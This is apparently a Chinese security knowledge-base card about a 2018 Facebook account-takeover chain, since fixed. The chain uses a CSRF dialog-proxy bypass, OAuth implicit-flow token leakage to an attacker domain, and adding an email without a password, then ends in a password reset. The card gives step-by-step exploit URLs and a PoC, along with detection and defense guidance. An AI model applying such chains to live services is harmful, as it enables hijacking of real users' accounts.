---
id: web-generic-auth-facebook-add-contactpoint-email-oauth-token-ato
title: Facebook 账号接管链：OAuth 隐式令牌回传 + add_contactpoint 免密添加邮箱 + 邮箱确认码 → 重置密码接管
type: scenario
domain: web
path: web/generic/auth
technique: facebook-add-contactpoint-email-oauth-token-ato
tags:
- auth
- account-takeover
- facebook
- oauth
- implicit-flow
- contact-point
- email
- password-reset
- csrf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1359
  verified_at: '2026-12-17T12:25:08+08:00'
  notes: 已对照原文全文核对（文章无图片）：步骤1 /ajax/appcenter/redirect_to_app→/v3.2/dialog/oauth 隐式流回传 access_token、步骤2 /add_contactpoint/dialog/submit 免密加邮箱且 next 再走 OAuth、步骤3 confirmcontact.php?c={CODE}&z=0&gfid={HASH} 或 /confirm_code/dialog/submit/ 确认、重置密码接管，以及时间线（2018-01-26 报出、2018-01-31 修复、2018-02-12 $25,000 赏金）均与原文一致；未设 affected_versions；未在本库复现。
url: /docs/web/generic/auth/web-generic-auth-facebook-add-contactpoint-email-oauth-token-ato/
draft: false
kb_aliases:
- Facebook 账号接管
- add_contactpoint 添加邮箱
- confirmcontact 确认码
- 免密添加联系邮箱接管
- OAuth access_token 账号接管
- dialog_DONOTUSE 账号接管
---

## 一句话结论

借助同源 `dialog_DONOTUSE?url=` 自动附 `fb_dtsg` 的 CSRF 绕过，把受害者的一次点击串成账号接管链：先用 `/ajax/appcenter/redirect_to_app` → `/v3.2/dialog/oauth` 把受害者 `access_token` 隐式流回传攻击者域识别身份；再用 `/add_contactpoint/dialog/submit/?contactpoint=<攻击者邮箱>&next=...` 无需密码确认就给受害者账号添加攻击者邮箱；最后用从自己邮箱拿到的确认码（`/confirmcontact.php?c={CODE}&z=0&gfid={HASH}`）确认邮箱，走忘记密码重置口令，接管账号。

## 原理

- **免密加联系点**：`/add_contactpoint/dialog/submit/` 把 `contactpoint` 邮箱挂到当前登录用户账号上，只要求已登录会话 + 合法 `fb_dtsg`，不要求输入密码；确认码只发往"新邮箱"——当新邮箱是攻击者的，确认码自然落到攻击者手里。
- **单 URL 串联**：该端点带 `next` 参数（成功后继续跳转的目标），可以一步接一步地把流程串成"点一个链接"；每一步的 POST 通过 `/comet/dialog_DONOTUSE/?url=` 自动附 `fb_dtsg` 完成（CSRF 绕过，见关联卡）。
- **用 OAuth 隐式流绕过重定向保护**：`next` 若是外站会被 Facebook 的重定向保护（linkshim）拦截，于是用 `/v3.2/dialog/oauth?response_type=token&client_id={ATTACKER_APP}&redirect_uri=...`（隐式流）做跳板——`access_token` 放在重定向 URL 的 fragment 里送回攻击者域名；攻击者 App 已被用户授权，授权页会自动同意（配合 `/ajax/appcenter/redirect_to_app`）。
- **token 的用途**：一是识别当前受害者是谁（用户 ID）；二是从攻击者邮箱的确认邮件里定位对应受害者的确认链接。
- **确认与接管**：确认链接是 `https://www.facebook.com/confirmcontact.php?c={CODE}&z=0&gfid={HASH}`（CODE/HASH 来自收到的邮件）；或者添加后页面被重定向到 `/settings?section=email` 显示新邮箱，再用带 `next` 的 `/confirm_code/dialog/submit/` 完成确认。邮箱一旦挂上，攻击者用"忘记密码"把口令重置到自己邮箱，即接管账号。

## 触发条件

- 站点存在"免密添加联系邮箱/手机"的端点，且确认只依赖对新联系点的验证（而新联系点在攻击者控制下）。
- 攻击者拥有可用的 OAuth 应用（已授权或可自助授权），能通过隐式流把受害者 access_token 带回自己的域名。
- 受害者为已登录用户并点击攻击者给出的链接；整条链在单次点击内完成，不针对特定用户。

## 利用步骤

1. 准备攻击者 OAuth App 与攻击者域邮箱（模板邮箱）。
2. 步骤 1 链接（拿 token 识别受害者）：
   ```text
   https://www.facebook.com/comet/dialog_DONOTUSE/?url=/ajax/appcenter/redirect_to_app%3fapp_id={ATTACKER_APP}%26ref=appcenter_top_grossing%26redirect_uri=https%3a//www.facebook.com/v3.2/dialog/oauth%3fresponse_type%3dtoken%26client_id%3d{ATTACKER_APP}%26redirect_uri%3d{DOUBLE_URL_ENCODED_LINK}%26scope%3d&preview=0&fbs=125&sentence_id&gift_game=0&scopes[0]=email&gdpv4_source=dialog
   ```
   受害者点击后 `access_token` 以 fragment 回到攻击者站点（JS 读取），用 token 识别受害者身份。
3. 步骤 2 链接（添加攻击者邮箱，并把 token 再次带回攻击者域）：
   ```text
   https://www.facebook.com/comet/dialog_DONOTUSE/?url=/add_contactpoint/dialog/submit/%3fcontactpoint={EMAIL_CHOSEN}%26next=/v3.2/dialog/oauth%253fresponse_type%253dtoken%2526client_id%253d{ATTACKER_APP}%2526redirect_uri%253d{DOUBLE_URL_ENCODED_LINK}
   ```
   `add_contactpoint` 无密码确认即把邮箱链到受害者账号，随后按 `next` 走 OAuth 再次把 token 送回攻击者域。
4. 攻击者在自己邮箱中找到 Facebook 确认邮件，取 `CODE` 与 `HASH`；让受害者访问：
   ```text
   https://www.facebook.com/confirmcontact.php?c={CODE}&z=0&gfid={HASH}
   ```
   （或让受害者进入 `/settings?section=email` 后用 `/confirm_code/dialog/submit/` 完成确认）
5. 邮箱加入受害者账号后，攻击者以该邮箱走"忘记密码"重置口令，完成账号接管。

## PoC

```text
# 步骤1：/ajax/appcenter/redirect_to_app → /v3.2/dialog/oauth 隐式流，把 access_token 带回攻击者域
https://www.facebook.com/comet/dialog_DONOTUSE/?url=/ajax/appcenter/redirect_to_app%3fapp_id={ATTACKER_APP}%26ref=appcenter_top_grossing%26redirect_uri=https%3a//www.facebook.com/v3.2/dialog/oauth%3fresponse_type%3dtoken%26client_id%3d{ATTACKER_APP}%26redirect_uri%3d{DOUBLE_URL_ENCODED_LINK}%26scope%3d&preview=0&fbs=125&sentence_id&gift_game=0&scopes[0]=email&gdpv4_source=dialog

# 步骤2：免密添加攻击者邮箱，next 指向 OAuth 隐式流再次回传 token
https://www.facebook.com/comet/dialog_DONOTUSE/?url=/add_contactpoint/dialog/submit/%3fcontactpoint={EMAIL_CHOSEN}%26next=/v3.2/dialog/oauth%253fresponse_type%253dtoken%2526client_id%253d{ATTACKER_APP}%2526redirect_uri%253d{DOUBLE_URL_ENCODED_LINK}

# 步骤3：用邮件里的 CODE/HASH 确认
https://www.facebook.com/confirmcontact.php?c={CODE}&z=0&gfid={HASH}
```

说明：原文给出以上 URL 结构与各步作用（时间线：2018-01-26 报出、2018-01-31 修复、2018-02-12 $25,000 赏金）；未在本库环境复现。

## 变体与关联

- CSRF 投递器原语：[[web-generic-csrf-same-origin-dialog-url-csrf-token-autoadd]]。
- 其它"换取/处理联系点"的接管链：[[web-generic-auth-password-reset-sms-phone-swap-account-takeover]]、[[web-generic-auth-phone-rebind-response-tamper-step-skip]]、[[web-generic-auth-password-reset-sms-code-step1-response-echo]]。
- OAuth 隐式流 / redirect 相关：[[web-generic-oauth-token-theft-open-redirect-fragment]]、[[web-generic-oauth-arbitrary-redirect-uri-code-theft]]、[[web-generic-oauth-token-theft-postmessage-proxy-page]]。
- 变体：手机号作联系点同理（用攻击者手机号接码）；若站点的确认接口也带 `next`，可继续把流程串成单链接；不依赖 OAuth 的简化路径是用 `/confirm_code/dialog/submit/` 完成确认。
- 边界：站点若要求改动邮箱前输入密码/二次验证，或要求确认操作在原登录会话内完成，则链断。

## 检测与防御

- 检测：账号新增联系邮箱后短时间出现密码重置/找回；同一会话内修改邮箱后立刻重置口令；OAuth 隐式流（response_type=token）的 redirect_uri 指向新注册/陌生域名；`/add_contactpoint/` 请求来自 dialog 代理 URL（Referer 异常）。
- 防御：添加/修改邮箱必须先验证密码或二次验证；确认动作须在原登录会话内完成并通知旧邮箱/手机号；新联系点生效延迟并站内告警；限制 OAuth 应用的 redirect_uri 精确白名单、改用授权码 + PKCE 并取消隐式流；敏感变更不要依赖可被通用 dialog 代理的 CSRF 令牌。
